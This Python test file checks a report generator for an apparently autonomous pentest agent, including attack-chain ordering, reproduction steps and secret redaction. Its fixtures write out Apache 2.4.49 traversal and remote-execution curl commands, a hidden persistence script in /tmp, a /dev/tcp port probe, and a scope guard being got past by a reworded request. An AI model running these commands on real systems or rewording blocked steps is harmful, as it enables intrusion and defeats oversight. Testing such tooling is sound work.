"""Report attack chain, manual reproduction steps and redaction."""

from __future__ import annotations

import json

from mini_cochise.reporting import generate_report


def _call(event_id: str, command: str, *, host: str | None = None, transport: str | None = None) -> dict:
    payload: dict[str, object] = {"command": command}
    if host is not None:
        payload["host"] = host
        payload["host_id"] = "attacker" if transport == "container" else "ctl-demo"
        payload["transport"] = transport or "http_shell"
    return {
        "id": event_id,
        "ts": "2026-12-22T00:00:00+00:00",
        "event": "tool_call",
        "tool": "run_shell",
        "args_summary": json.dumps(payload, ensure_ascii=False),
    }


def _result(event_id: str, *, ok: bool = True, stdout: str = "", exit_code: int | None = 0, error: str | None = None, raw: str | None = None) -> dict:
    if raw is None:
        payload: dict[str, object] = {
            "ok": ok,
            "exit_code": exit_code,
            "stdout": stdout,
            "stderr": "",
            "truncated": False,
        }
        if error:
            payload["error"] = error
        raw = json.dumps(payload, ensure_ascii=False)
    return {
        "id": event_id,
        "ts": "2026-12-22T00:00:01+00:00",
        "event": "tool_result",
        "tool": "run_shell",
        "result_summary": raw,
    }


def _snapshot() -> dict:
    return {
        "id": "sess-report-chain",
        "project_id": "proj-demo",
        "project_name": "实验室",
        "task_title": "8081 利用与持久化",
        "mode": "live",
        "custom": True,
        "target": "http://10.0.0.5:8081",
        "scope": ["10.0.0.5:8081", "http://10.0.0.5:8081/", "10.0.0.6:22"],
        "instructions": "授权测试",
        "status": "completed",
        "stop_reason": "agent_finished",
        "success": True,
        "summary": "取得受控 Shell 并验证持久化",
        "steps_used": 8,
        "total_tokens": 1200,
        "duration_s": 42.5,
        "review": {"status": "pending", "notes": "", "tags": []},
    }


def _exploit_events() -> list[dict]:
    secret = "TOP_SECRET_TOKEN_XYZ"
    return [
        _call("E1", "curl -sS -i http://10.0.0.5:8081/ -H 'X-Test: TOP_SECRET_TOKEN_XYZ'"),
        _result("E2", stdout="HTTP/1.1 200 OK\nServer: Apache/2.4.49 (Unix)\n\n<html>It works</html>"),
        # Blocked attempt: must stay in limitations, not in the successful chain.
        _call("E3", "curl --path-as-is 'http://10.0.0.5:8081/icons/.%2e/%2e%2e/etc/passwd'"),
        {
            "id": "E4",
            "event": "tool_result",
            "tool": "run_shell",
            "result_summary": "error: scope guard rejected command /icons/.%2e/../etc/passwd",
        },
        _call("E5", "curl --path-as-is --request-target '/icons/.%2e/%2e%2e/%2e%2e/etc/passwd' 'http://10.0.0.5:8081/'"),
        _result("E6", stdout="HTTP/1.1 200 OK\nServer: Apache/2.4.49 (Unix)\n\nroot:x:0:0:root:/root:/bin/bash\n"),
        _call("E7", "curl --path-as-is -X POST --request-target '/cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh' 'http://10.0.0.5:8081/' --data-binary 'id; hostname'"),
        _result("E8", stdout="uid=1(daemon) gid=1(daemon) groups=1(daemon)\nredhost\n"),
        _call("E9", "curl ... --data-binary 'printf ... | base64 -d > /tmp/.hc/gate.sh; chmod 700 /tmp/.hc/gate.sh'"),
        _result("E10", stdout="gate_syntax_ok\nagent_syntax_ok\n"),
        _call("E11", "curl ... --data-binary 'setsid /bin/bash /tmp/.hc/agent.sh >/dev/null 2>&1 & echo AGENT_LAUNCHED_VIA_COCHISE'"),
        _result("E12", stdout="AGENT_LAUNCHED_VIA_COCHISE\n"),
        _call("E13", "curl --request-target '/tmp/.hc/gate.sh' 'http://10.0.0.5:8081/' --data-binary 'id; cat /tmp/.hc/channel_marker'"),
        _result("E14", stdout="uid=1(daemon) gid=1(daemon)\nCOCHISE_PERSIST_MARKER_8081\n"),
        _call("E15", "curl --request-target '/tmp/.hc/gate.sh' 'http://10.0.0.5:8081/' --data-binary 'echo GATE_ALIVE_AFTER_REBOOT; id'"),
        _result("E16", stdout="GATE_ALIVE_AFTER_REBOOT\nuid=1(daemon) gid=1(daemon)\n"),
        _call(
            "E17",
            "/bin/bash -c 'for p in 22 80; do (exec 3<>/dev/tcp/10.0.0.6/$p) 2>/dev/null && echo open:$p; done'",
            host="192.0.0.5 · Web 网关",
            transport="http_shell",
        ),
        _result("E18", stdout="open:22\nprobe-done\n"),
        # Simple diagnostics must not clutter the chain.
        _call("E19", "whoami"),
        _result("E20", stdout="root\n"),
        _call("E21", "id; hostname; echo REMOTE_SHELL_VIA_COCHISE_OK", host="192.0.0.5 · Web 网关", transport="http_shell"),
        _result("E22", stdout="uid=1(daemon) gid=1(daemon)\nredhost\nREMOTE_SHELL_VIA_COCHISE_OK\n"),
        _call("E23", "echo SHELL_STYLE_OK; id", host="192.0.0.5 · Web 网关", transport="http_shell"),
        _result("E24", stdout="SHELL_STYLE_OK\nuid=1(daemon) gid=1(daemon)\n"),
    ]


def test_attack_chain_and_reproduction_are_derived_from_successful_evidence():
    report = generate_report(_snapshot(), _exploit_events(), extra_secrets=("TOP_SECRET_TOKEN_XYZ",))
    chain = report["attack_chain"]
    steps = report["reproduction_steps"]

    assert [item["stage"] for item in chain] == [
        "recon",
        "traversal_read",
        "rce_verify",
        "persistence_deploy",
        "persistence_launch",
        "persistence_verify",
        "persistence_reboot_check",
        "lateral_probe",
        "remote_shell_verify",
    ]
    assert len(steps) == len(chain)
    assert [item["evidence"] for item in chain] == [
        ["E1", "E2"],
        ["E5", "E6"],
        ["E7", "E8"],
        ["E9", "E10"],
        ["E11", "E12"],
        ["E13", "E14"],
        ["E15", "E16"],
        ["E17", "E18"],
        ["E21", "E22"],
    ]
    # The failed attempt and bare diagnostic are absent from both sections.
    serialized_chain = json.dumps(chain, ensure_ascii=False)
    assert "E3" not in serialized_chain and "E4" not in serialized_chain
    assert "E19" not in serialized_chain and "E20" not in serialized_chain
    # Duplicate remote-shell checks collapse to the first representative step.
    assert "E23" not in serialized_chain and "SHELL_STYLE_OK" not in serialized_chain

    assert "Apache/2.4.49" in chain[0]["summary"]
    assert "root:x:0:0" in chain[1]["summary"]
    assert "uid=1(daemon)" in chain[2]["summary"]
    assert "gate_syntax_ok" in chain[3]["summary"]
    assert "AGENT_LAUNCHED_VIA_COCHISE" in chain[4]["summary"]
    assert "COCHISE_PERSIST_MARKER_8081" in chain[5]["summary"]
    assert "GATE_ALIVE_AFTER_REBOOT" in chain[6]["summary"]
    assert "open:22" in chain[7]["summary"]
    assert "REMOTE_SHELL_VIA_COCHISE_OK" in chain[8]["summary"]

    first = steps[0]
    assert first["where"] == "攻击机 mini-attacker（容器）"
    assert first["command_kind"] == "shell"
    assert "curl -sS" in first["command"] and "http://10.0.0.5:8081/" in first["command"]
    assert "TOP_SECRET_TOKEN_XYZ" not in first["command"]
    assert "[REDACTED]" in first["command"]
    assert "Apache/2.4.49" in first["expected"]
    remote = steps[-1]
    assert "控制终端" in remote["where"] and "192.0.0.5 · Web 网关" in remote["where"]
    assert remote["command"] == "id; hostname; echo REMOTE_SHELL_VIA_COCHISE_OK"
    assert remote["evidence"] == ["E21", "E22"]

    markdown = report["markdown"]
    for heading in (
        "## 3. 攻击链",
        "## 4. 人工复现步骤",
        "### 步骤 1 · 目标探测与服务指纹",
        "### 步骤 9 · 受控主机 Shell 接入验证",
        "## 5. 工具与命令时间线",
        "## 9. 限制与人工复核",
    ):
        assert heading in markdown, heading
    assert "只保留成功执行的步骤" in markdown
    assert "复现前先确认授权范围" in markdown
    assert "http://10.0.0.5:8081" in markdown
    assert "证据 #E21、#E22" in markdown
    assert "scope guard rejected command" in markdown

    # Redaction applies to both markdown and the new structured fields.
    for field in ("markdown", "attack_chain", "reproduction_steps"):
        assert "TOP_SECRET_TOKEN_XYZ" not in json.dumps(report[field], ensure_ascii=False)


def test_truncated_event_json_is_recovered_for_chain_and_reproduction():
    events = [
        _call("E1", "curl -sS -i http://10.0.0.5:8081/"),
        _result(
            "E2",
            raw='{"ok": true, "exit_code": 0, "stdout": "HTTP/1.1 200 OK\\nServer: Apache/2.4.49 (Unix)\\n\\nroot:x:0',
        ),
    ]
    report = generate_report(_snapshot(), events)
    assert [item["stage"] for item in report["attack_chain"]] == ["recon"]
    assert "Apache/2.4.49" in report["attack_chain"][0]["summary"]
    assert report["reproduction_steps"][0]["command"] == "curl -sS -i http://10.0.0.5:8081/"


def test_http_tool_operations_get_a_reproduction_command():
    events = [
        {
            "id": "E1",
            "event": "tool_call",
            "tool": "http_request",
            "args_summary": json.dumps(
                {
                    "method": "POST",
                    "url": "http://10.0.0.5:8081/login",
                    "headers": {"X-Demo": "1"},
                    "body": "user=demo",
                }
            ),
        },
        {
            "id": "E2",
            "event": "tool_result",
            "tool": "http_request",
            "result_summary": json.dumps(
                {
                    "ok": True,
                    "status_code": 201,
                    "headers": {"server": "Demo/1.0"},
                    "body": "created",
                    "url": "http://10.0.0.5:8081/login",
                }
            ),
        },
    ]
    report = generate_report(_snapshot(), events)
    assert [item["stage"] for item in report["attack_chain"]] == ["http_probe"]
    step = report["reproduction_steps"][0]
    assert step["command_kind"] == "http"
    assert "curl -sS -i -X POST" in step["command"]
    assert "http://10.0.0.5:8081/login" in step["command"]
    assert "X-Demo: 1" in step["command"]
    assert "user=demo" in step["command"]
    assert step["expected"] == "HTTP 201 · server: Demo/1.0"


def test_report_without_successful_operations_has_explicit_empty_states():
    events = [
        _call("E1", "whoami"),
        _result("E2", stdout="root\n"),
        _call("E3", "curl http://10.0.0.5:8081/admin"),
        _result("E4", ok=False, exit_code=None, error="connection refused"),
    ]
    report = generate_report(_snapshot(), events)
    assert report["attack_chain"] == []
    assert report["reproduction_steps"] == []
    assert "暂无可归纳的攻击链" in report["markdown"]
    assert "暂无可提供的人工复现步骤" in report["markdown"]
    assert "connection refused" in report["markdown"]


def test_p12_unreachable_report_keeps_only_accepted_proof_submission():
    events = [
        _call(
            "E6",
            "curl -v --max-time 10 http://10.0.0.5:8081/ 2>&1; "
            "timeout 5 bash -c '</dev/tcp/10.0.0.5/8081' 2>&1",
        ),
        _result(
            "E7",
            stdout=(
                "* Uses proxy env variable http_proxy == 'http://egress-proxy:3128'\n"
                "* Trying 172.19.0.2:3128...\n"
                "% Total    % Received\n"
            ),
        ),
        {
            "id": "E10",
            "event": "tool_call",
            "tool": "submit_proof",
            "args_summary": '<redacted proof with a proof-like token>',
        },
        {
            "id": "E11",
            "event": "tool_result",
            "tool": "submit_proof",
            "result_summary": json.dumps(
                {
                    "status": "rejected",
                    "accepted": False,
                    "reason": "proof-like token present in unreachable report",
                }
            ),
        },
        {
            "id": "E14",
            "event": "tool_call",
            "tool": "submit_proof",
            "args_summary": '{"proof": "<redacted>"}',
        },
        {
            "id": "E15",
            "event": "tool_result",
            "tool": "submit_proof",
            "result_summary": json.dumps(
                {
                    "status": "accepted",
                    "accepted": True,
                    "reason": "unreachable report with no fabricated proof",
                }
            ),
        },
        {
            "id": "E23",
            "event": "assistant_message",
            "result_summary": json.dumps({"content": "verifier accepted a candidate proof"}),
        },
    ]
    snapshot = _snapshot()
    snapshot["summary"] = ""
    report = generate_report(snapshot, events)
    chain = report["attack_chain"]
    assert [item["stage"] for item in chain] == ["connectivity_probe", "proof_submission"]
    assert [item["evidence"] for item in chain] == [["E6", "E7"], ["E14", "E15"]]
    assert "无可读摘要" in chain[0]["summary"]
    assert chain[0]["title"] == "目标端口与连通性探活"
    assert chain[1]["summary"] == "accepted: unreachable report with no fabricated proof"
    assert "E10" not in json.dumps(chain, ensure_ascii=False)
    assert "E11" not in json.dumps(chain, ensure_ascii=False)

    markdown = report["markdown"]
    assert "verifier accepted a candidate proof" in markdown
    assert "以下按事件时间顺序归纳 2 个有证据支撑的关键阶段" in markdown
    assert "验证提交被驳回：proof-like token present in unreachable report" in markdown
    assert "submit_proof accepted：unreachable report with no fabricated proof" in markdown
    endpoints_section = markdown.split("## 6. 资产与端点", 1)[1].split("## 7.", 1)[0]
    assert "http://egress-proxy:3128" not in endpoints_section
    assert "http://10.0.0.5:8081" in endpoints_section
